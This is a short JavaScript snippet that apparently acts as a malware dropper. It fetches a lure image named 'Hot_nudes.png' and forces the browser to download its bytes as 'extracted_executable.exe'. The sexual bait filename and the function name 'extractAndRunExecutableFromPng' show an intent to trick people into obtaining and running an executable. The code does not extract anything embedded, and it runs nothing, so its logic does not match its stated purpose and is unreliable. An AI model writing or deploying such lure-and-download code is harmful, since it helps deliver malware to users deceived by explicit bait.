function extractAndRunExecutableFromPng(pngPath) {
    fetch(pngPath)
        .then(response => response.blob())
        .then(blob => {
            const reader = new FileReader();
            reader.readAsDataURL(blob);
            reader.onloadend = function() {
                const base64data = reader.result.split(',')[1];
                const byteCharacters = atob(base64data);
                const byteNumbers = new Array(byteCharacters.length);
                for (let i = 0; i < byteCharacters.length; i++) {
                    byteNumbers[i] = byteCharacters.charCodeAt(i);
                }
                const byteArray = new Uint8Array(byteNumbers);
                const blob = new Blob([byteArray], { type: 'application/octet-stream' });
                const url = URL.createObjectURL(blob);
                const a = document.createElement('a');
                a.href = url;
                a.download = 'extracted_executable.exe';
                document.body.appendChild(a);
                a.click();
                document.body.removeChild(a);
                URL.revokeObjectURL(url);
            };
        });
}

extractAndRunExecutableFromPng('Hot_nudes.png');
